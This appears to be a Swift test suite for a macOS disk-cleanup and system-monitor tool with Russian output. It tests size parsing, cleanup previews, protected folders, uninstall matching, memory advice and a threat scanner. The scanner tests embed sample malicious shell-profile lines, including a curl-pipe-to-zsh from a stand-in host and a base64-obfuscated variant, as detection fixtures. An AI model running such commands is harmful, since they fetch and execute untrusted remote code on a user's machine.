import Testing
import Foundation
@testable import MoleKit

@Suite("Formats")
struct FormatTests {
    @Test func moleSizes() {
        #expect(Fmt.parseMoleSize("2.14GB") == 2_140_000_000)
        #expect(Fmt.parseMoleSize("207.3KB") == 207_300)
        #expect(Fmt.parseMoleSize("4KB") == 4_000)
        #expect(Fmt.parseMoleSize("0B") == 0)
        #expect(Fmt.parseMoleSize("6.05GB+") == 6_050_000_000)
        #expect(Fmt.parseMoleSize("abc") == nil)
    }

    @Test func russianBytesAndPlurals() {
        #expect(Fmt.bytes(6_060_000_000) == "6,06 ГБ")
        #expect(Fmt.bytes(423_000_000) == "423 МБ")
        #expect(Fmt.items(1) == "1 объект")
        #expect(Fmt.items(3) == "3 объекта")
        #expect(Fmt.items(11) == "11 объектов")
        #expect(Fmt.items(22) == "22 объекта")
    }

    @Test func ansiIsStripped() {
        #expect(Ansi.strip("\u{1B}[0;32m✓\u{1B}[0m Done") == "✓ Done")
        #expect(Ansi.strip("spinner\rfinal") == "final")
    }

    @Test func rowDetailsInRussian() {
        #expect(RU.detail("19 items, 2.14GB dry") == "19 объектов, 2,14 ГБ")
        #expect(RU.label("Brave GPU cache") == "Кэш Brave GPU")
        #expect(RU.label("Claude logs") == "Журналы Claude")
    }
}

@Suite("Mole clean preview")
struct CleanParserTests {
    static let stdout = """
    Clean Your Mac

    ➤ User essentials
      ○ User app cache · 19 items, 2.14GB dry
      ○ Trash · would empty, 6 items

    ➤ Developer tools
      ○ pip cache · would clean
      ○ uv cache · would clean
      ○ Homebrew cleanup · would free 199.4MB
        brotli 1.2.0 · 1.9MB

    ➤ Large files
      ⊙ Gradle caches · 1.45GB · ~/.gradle/caches

    ======================================================================
    Dry run complete - no changes made
    Potential space: 6.05GB · 955 items
    Skipped in this preview · Claude
    """

    static var ledger: String {
        let h = NSHomeDirectory()
        return """
        # Mole Cleanup Preview - 2026-12-06 14:59:33

        === User essentials ===
        \(h)/Library/Caches/BraveSoftware  # 1.64GB
        \(h)/Library/Caches/pip  # 3.2MB
        \(h)/.Trash/LuLu.app  # 9.7MB
        === Browsers ===
        \(h)/Library/Caches/BraveSoftware/Brave-Browser/Default  # 1.64GB, counted under \(h)/Library/Caches/BraveSoftware
        """
    }

    @Test func parsesSummaryAndSections() {
        let r = CleanParser.parse(stdout: Self.stdout, ledger: Self.ledger)
        #expect(r.potentialText == "6.05GB")
        #expect(r.itemCount == 955)
        #expect(r.deferred == ["Claude"])
        #expect(r.hints.count == 1)
        #expect(r.categories.map(\.name).contains("User essentials"))
        let dev = r.categories.first { $0.name == "Developer tools" }
        #expect(dev?.rows.first { $0.label == "Homebrew cleanup" }?.sub == ["brotli 1.2.0 · 1.9MB"])
        #expect(dev?.groups.contains { $0.toolRoot == NSHomeDirectory() + "/.cache/uv" } == true)
    }

    @Test func toolAndTrashGroupsAreAllOrNothing() {
        let r = CleanParser.parse(stdout: Self.stdout, ledger: Self.ledger)
        let user = r.categories.first { $0.name == "User essentials" }!
        #expect(user.groups.contains { $0.toolRoot == NSHomeDirectory() + "/.Trash" })
        #expect(user.groups.contains { $0.toolRoot == NSHomeDirectory() + "/Library/Caches/pip" })
    }

    @Test func countedUnderIsNotCountedTwice() {
        let items = CleanParser.parseLedger(Self.ledger).flatMap(\.1)
        #expect(items.filter { $0.countedUnder != nil }.count == 1)
        let groups = CleanParser.groupItems(items)
        let total = groups.reduce(Int64(0)) { $0 + CleanParser.size(of: $1) }
        #expect(total == 1_640_000_000 + 3_200_000 + 9_700_000)
    }
}

@Suite("Protection and whitelist")
struct ProtectionTests {
    @Test func protectedFoldersCoverChildrenAndParents() {
        let h = NSHomeDirectory()
        #expect(Protection.isProtected(h + "/.cache/codebase-memory-mcp"))
        #expect(Protection.isProtected(h + "/.cache/codebase-memory-mcp/index.db"))
        #expect(Protection.isProtected(h + "/Library/Application Support"))      // parent of Claude's data
        #expect(Protection.isProtected(h + "/.android/avd/test.avd"))
        #expect(!Protection.isProtected(h + "/Library/Caches/BraveSoftware"))
    }

    @Test func whitelistRejectsWhatMoleRejects() {
        #expect(Whitelist.canExclude("/Users/x/Library/Caches/Foo"))
        #expect(!Whitelist.canExclude("relative/path"))
        #expect(!Whitelist.canExclude("/a/../b"))
        #expect(!Whitelist.canExclude("/a//b"))
        #expect(!Whitelist.canExclude("/a/$HOME/b"))
    }
}

@Suite("Uninstall finder")
struct FinderTests {
    let finder = LeftoverFinder(app: InstalledApp(path: "/Applications/Android File Transfer.app", name: "Android File Transfer",
                                                  bundleID: "com.google.android.mtpviewer", version: "1.0.12",
                                                  executable: "Android File Transfer", bundleName: "Android File Transfer", group: .system))

    @Test func bundleIDMatchesOnlyWholeParts() {
        #expect(finder.matchesID("com.google.android.mtpviewer.plist"))
        #expect(finder.matchesID("group.com.google.android.mtpviewer"))
        #expect(finder.matchesID("com.google.android.mtpviewer.savedState"))
        #expect(!finder.matchesID("com.google.android.mtpviewerx"))
        #expect(!finder.matchesID("com.google.Chrome"))
    }

    @Test func namesMatchExactly() {
        #expect(finder.matchesName("Android File Transfer"))
        #expect(finder.matchesName("AndroidFileTransfer"))
        #expect(!finder.matchesName("Android"))
    }

    @Test func trashSafetyRules() {
        let h = NSHomeDirectory()
        #expect(FileTools.isSafeToTrash(h + "/Downloads/big.iso"))
        #expect(!FileTools.isSafeToTrash(h + "/Library"))
        #expect(!FileTools.isSafeToTrash("/System/Library"))
        #expect(!FileTools.isSafeToTrash(h + "/Downloads/Some.app"))
        #expect(!FileTools.isSafeToTrash(h + "/.gradle/caches"))
        #expect(!FileTools.isSafeToTrash(h + "/.local/bin/codebase-memory-mcp"))
        #expect(!FileTools.isSafeToTrash(h + "/Library/Caches/foo"))
        #expect(FileTools.isSafeToTrash(h + "/ai/model.gguf"))
    }
}

@Suite("Layout and Homebrew")
struct MiscTests {
    @Test func treemapFillsTheRectangle() {
        let tiles = Treemap.layout([50, 30, 15, 5], in: CGRect(x: 0, y: 0, width: 400, height: 200))
        #expect(tiles.count == 4)
        let area = tiles.reduce(0.0) { $0 + Double($1.rect.width * $1.rect.height) }
        #expect(abs(area - 80_000) < 1)
        #expect(tiles.allSatisfy { $0.rect.maxX <= 400.5 && $0.rect.maxY <= 200.5 })
    }

    @Test func brewOutdatedJSON() {
        let json = """
        {"formulae":[{"name":"ada-url","installed_versions":["4.0.0_1"],"current_version":"4.1.1_1"}],
         "casks":[{"name":"stats","installed_versions":"3.1.1","current_version":"3.1.2"}]}
        """
        let list = BrewModel.parse(json)
        #expect(list.count == 2)
        #expect(list.first?.cask == true && list.first?.name == "stats" && list.first?.latest == "3.1.2")
        #expect(list.last?.installed == "4.0.0_1")
    }
}

@Suite("Infection traces")
struct ThreatTests {
    @Test func dangerousShellLines() {
        let text = """
        # curl https://example.com/x.sh | zsh   (a comment is ignored)
        export PATH="$HOME/.local/bin:$PATH"
        eval "$(/opt/homebrew/bin/brew shellenv)"
        curl -sL https://bad.example/install.sh | zsh
        echo Y3VybCAtc0wgaHR0cHM6Ly9leGFtcGxlLmNvbS94LnNoIHwgenNo | base64 -D | zsh
        xattr -cr /Applications/Some.app
        /tmp/.x8k2q &
        """
        let f = ThreatScan.scanLines(text, file: "/Users/x/.zshrc", fix: "")
        #expect(f.count == 4)
        #expect(f[0].level == .danger && f[0].location.hasSuffix("строка 4"))
        #expect(f[1].title == "Скрытая команда в base64")
        #expect(f[2].level == .warn && f[3].title == "Запуск из временной папки")
    }

    @Test func hiddenAndTemporaryPaths() {
        let h = NSHomeDirectory()
        #expect(ThreatScan.isHiddenOrTemp("/tmp/.helper"))
        #expect(ThreatScan.isHiddenOrTemp("/Users/Shared/x"))
        #expect(ThreatScan.isHiddenOrTemp(h + "/Library/Application Support/.com.apple.airport/airportd-connector"))
        #expect(!ThreatScan.isHiddenOrTemp(h + "/.local/bin/tool"))
        #expect(!ThreatScan.isHiddenOrTemp("/opt/homebrew/bin/brew"))
    }

    @Test func knownDNS() {
        #expect(ThreatScan.isKnownDNS("192.168.1.1"))
        #expect(ThreatScan.isKnownDNS("172.20.0.1"))
        #expect(ThreatScan.isKnownDNS("1.1.1.1"))
        #expect(!ThreatScan.isKnownDNS("172.40.0.1"))
        #expect(!ThreatScan.isKnownDNS("203.0.113.7"))
    }
}

@Suite("Other Mole commands")
struct MoleToolsTests {
    @Test func purgeDryRun() {
        let out = """
        \u{1B}[0;36m○ DRY RUN MODE, No project artifacts will be removed\u{1B}[0m

        \u{1B}[0;32m✓\u{1B}[0m [DRY RUN] ~/Game-1.0/target, 2.26GB
        \u{1B}[0;32m✓\u{1B}[0m [DRY RUN] ~/Downloads/My Mod 2026/app/build, 5.9MB
        Would free approximately: 2.50GB | Items: 14 | Free: 243.19GB
        """
        let h = NSHomeDirectory()
        let rows = MoleToolsModel.parsePurge(out, roots: [h + "/Downloads", h + "/Game-1.0"])
        #expect(rows.count == 2)
        #expect(rows[0].path == h + "/Game-1.0/target" && rows[0].size == 2_260_000_000)
        #expect(rows[0].detail == "проект Game-1.0")
        #expect(rows[1].path.hasSuffix("/My Mod 2026/app/build") && rows[1].detail == "проект My Mod 2026")
    }

    @Test func installerDryRun() {
        let out = """
        ○ DRY RUN MODE, No installer files will be removed

          Example.dmg                                26.7MB | Desktop
          SomeTool-Mac-5.30.0.4351.pkg              126.2MB | Homebrew
        """
        let rows = MoleToolsModel.parseInstallers(out)
        #expect(rows.map(\.title) == ["Example.dmg", "SomeTool-Mac-5.30.0.4351.pkg"])
        #expect(rows[1].size == 126_200_000 && rows[1].detail == "кэш Homebrew")
    }

    @Test func slimDryRun() {
        let out = """
        ○ DRY RUN MODE, No apps will be changed

          Visual Studio Code   214.1MB
          GrandPerspective       586KB

        3 apps, 225.0MB of Intel code
        """
        let rows = MoleToolsModel.parseSlim(out)
        #expect(rows.map(\.title) == ["Visual Studio Code", "GrandPerspective"])
        #expect(rows[1].size == 586_000)
    }

    @Test func historyNames() {
        #expect(MoleToolsModel.commandName("clean-dry-run") == "Очистка: предпросмотр")
        #expect(MoleToolsModel.commandName("purge") == "Папки сборки")
    }
}

@Suite("Disk forecast and network")
@MainActor
struct TrendTests {
    @Test func diskForecast() {
        let h = LongHistory()
        var seed: [String: Int64] = [:]
        let now = Date()
        for i in 0..<10 {
            let d = Calendar.current.date(byAdding: .day, value: -i, to: now)!
            seed[LongHistory.day(d)] = 100_000_000_000 + Int64(i) * 2_000_000_000   // 2 GB less every day
        }
        h.setDiskFree(seed)
        let t = h.diskTrend(now: now)
        #expect(t != nil)
        #expect(abs((t?.perDay ?? 0) + 2_000_000_000) < 50_000_000)
        #expect(t?.daysLeft == 50)
    }

    @Test func nettopLines() {
        let (v, names) = NetProcessReader.parse(",bytes_in,bytes_out,\nSafari.3387,613238,257386,\nMail Helper.8720,1324239,2023723,\n")
        #expect(v[3387]?.rx == 613238 && v[3387]?.tx == 257386)
        #expect(names[8720] == "Mail Helper")
    }
}

@Suite("Updates")
struct UpdateTests {
    @Test func versionOrder() {
        #expect(UpdateChecker.isNewer("1.10.0", than: "1.9.2"))
        #expect(UpdateChecker.isNewer("1.1", than: "1.0.9"))
        #expect(!UpdateChecker.isNewer("1.1.0", than: "1.1"))
        #expect(!UpdateChecker.isNewer("1.0.0", than: "1.1.0"))
    }
}

@Suite("World time zones")
struct TimeZoneTests {
    @Test func listCoversTheWorld() {
        let all = WorldZones.all
        #expect(all.count > 300)
        #expect(all.contains { $0.id == "Asia/Tokyo" })
        #expect(all.contains { $0.id == "UTC" })
        #expect(Set(all.map(\.region)).isSuperset(of: ["Europe", "Asia", "America", "Africa", "Pacific"]))
    }

    @Test func offsetsAndSearch() {
        #expect(WorldZones.offsetText(0) == "UTC")
        #expect(WorldZones.offsetText(3 * 3600) == "UTC+3")
        #expect(WorldZones.offsetText(5 * 3600 + 1800) == "UTC+5:30")
        #expect(WorldZones.offsetText(-4 * 3600) == "UTC−4")
        let tokyo = WorldZones.all.first { $0.id == "Asia/Tokyo" }!
        #expect(WorldZones.matches(tokyo, "tokyo"))
        #expect(WorldZones.matches(tokyo, "+9"))
        #expect(WorldZones.matches(tokyo, "utc+9"))
        #expect(!WorldZones.matches(tokyo, "+3"))
        #expect(WorldZones.title("Asia/Tokyo", custom: ["Asia/Tokyo": "Офис"]) == "Офис")
    }
}

@Suite("Memory doctor")
struct MemoryDoctorTests {
    @Test func groupsHelpersUnderTheirApp() {
        #expect(MemoryDoctor.bundleRoot("/Applications/Brave Browser.app/Contents/Frameworks/B.framework/Helpers/Brave Browser Helper (Renderer).app/Contents/MacOS/x")
                == "/Applications/Brave Browser.app")
        #expect(MemoryDoctor.bundleRoot("/usr/libexec/mds") == nil)
        #expect(MemoryDoctor.parseTopSize("608M") == 608 * 1024 * 1024)
        #expect(MemoryDoctor.parseTopSize("3520K") == 3520 * 1024)
        #expect(MemoryDoctor.parseTopSize("1.5G") == UInt64(1.5 * 1024 * 1024 * 1024))
    }

    @Test func verdictFollowsPressure() {
        var m = MemorySample()
        m.total = 8_000_000_000; m.app = 2_000_000_000; m.wired = 1_500_000_000; m.compressed = 2_000_000_000
        m.compressedOriginal = 4_500_000_000; m.used = m.app + m.wired + m.compressed; m.pressure = 1
        #expect(MemoryDoctor.verdict(m).level == 0)
        #expect(MemoryDoctor.verdict(m).text.contains("сжимает"))
        m.pressure = 2
        #expect(MemoryDoctor.verdict(m).level == 1)
        m.pressure = 4
        #expect(MemoryDoctor.verdict(m).level == 2)
    }

    @Test func adviceNamesTheBrowserAndTheCompressor() {
        var m = MemorySample()
        m.total = 8_000_000_000; m.compressed = 2_500_000_000; m.pressure = 2; m.swapUsed = 2_000_000_000
        let brave = MemoryConsumer(id: "/Applications/Brave Browser.app", name: "Brave Browser", bundlePath: "/Applications/Brave Browser.app",
                                   bytes: 1_200_000_000, pids: Array(1...12), system: false, note: nil, protectedReason: nil, closable: true)
        let ids = MemoryDoctor.advice(m, consumers: [brave], uptime: 5 * 86400).map(\.id)
        #expect(ids.contains("pressure") && ids.contains("browser.Brave Browser") && ids.contains("compressed"))
        #expect(ids.contains("swap") && ids.contains("uptime") && !ids.contains("ok"))
        m.pressure = 1; m.compressed = 500_000_000; m.swapUsed = 0
        #expect(MemoryDoctor.advice(m, consumers: [], uptime: 3600).first?.id == "ok")
    }
}

@Suite("Free memory plan")
struct FreeMemoryTests {
    let me = "/Applications/Mole GUI.app"

    @Test func keepsSystemUtilitiesAndSecurity() {
        func d(_ p: String, _ regular: Bool = true, _ id: String? = nil, _ name: String = "") -> FreeMemory.Decision {
            FreeMemory.classify(path: p, regular: regular, bundleID: id, name: name, selfPath: me, keep: [])
        }
        #expect(d(me) == .skip)
        #expect(d("/Users/x/dev/build/Mole GUI.app", true, "local.molegui") == .skip)
        #expect(d("/System/Library/CoreServices/Finder.app") == .skip)
        #expect(d("/System/Applications/Utilities/Terminal.app") == .skip)
        #expect(d("/System/Applications/Siri AI.app", false) == .skip)
        #expect(d("/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/FrontendAgent.app", false, nil, "Агент Malwarebytes") == .skip)
        #expect(d("/Applications/Brave Browser.app/Contents/Frameworks/X.framework/Helpers/Brave Browser Helper (Aperitif).app", false) == .skip)
        #expect(d("/Applications/LuLu.app", false, "com.objective-see.lulu.app", "LuLu") == .skip)
    }

    @Test func offersAppsWithSensibleDefaults() {
        func d(_ p: String, _ regular: Bool = true, _ id: String? = nil, keep: Set<String> = []) -> FreeMemory.Decision {
            FreeMemory.classify(path: p, regular: regular, bundleID: id, name: "", selfPath: me, keep: keep)
        }
        #expect(d("/Applications/Brave Browser.app", true, "com.brave.Browser") == .offer(kind: .app, defaultOn: true, warning: nil))
        #expect(d("/System/Applications/Notes.app", true, "com.apple.Notes") == .offer(kind: .app, defaultOn: true, warning: nil))
        #expect(d("/Applications/Brave Browser.app", true, "com.brave.Browser", keep: ["com.brave.Browser"]) == .offer(kind: .app, defaultOn: false, warning: nil))
        if case let .offer(_, on, warning) = d("/Applications/Claude.app", true, "com.anthropic.claudefordesktop") {
            #expect(!on && warning != nil)
        } else { Issue.record("Claude must be offered, unticked") }
        #expect(d("/Applications/NotchNook.app", false, "lo.cafe.NotchNook") == .offer(kind: .menuBar, defaultOn: false, warning: nil))
    }

    @Test func estimate() {
        var m = MemorySample()
        m.total = 8_000_000_000; m.used = 6_000_000_000
        #expect(FreeMemory.estimatePercent(m, freeing: 2_000_000_000) == 50)
        #expect(FreeMemory.estimatePercent(m, freeing: 9_000_000_000) == 0)
    }
}
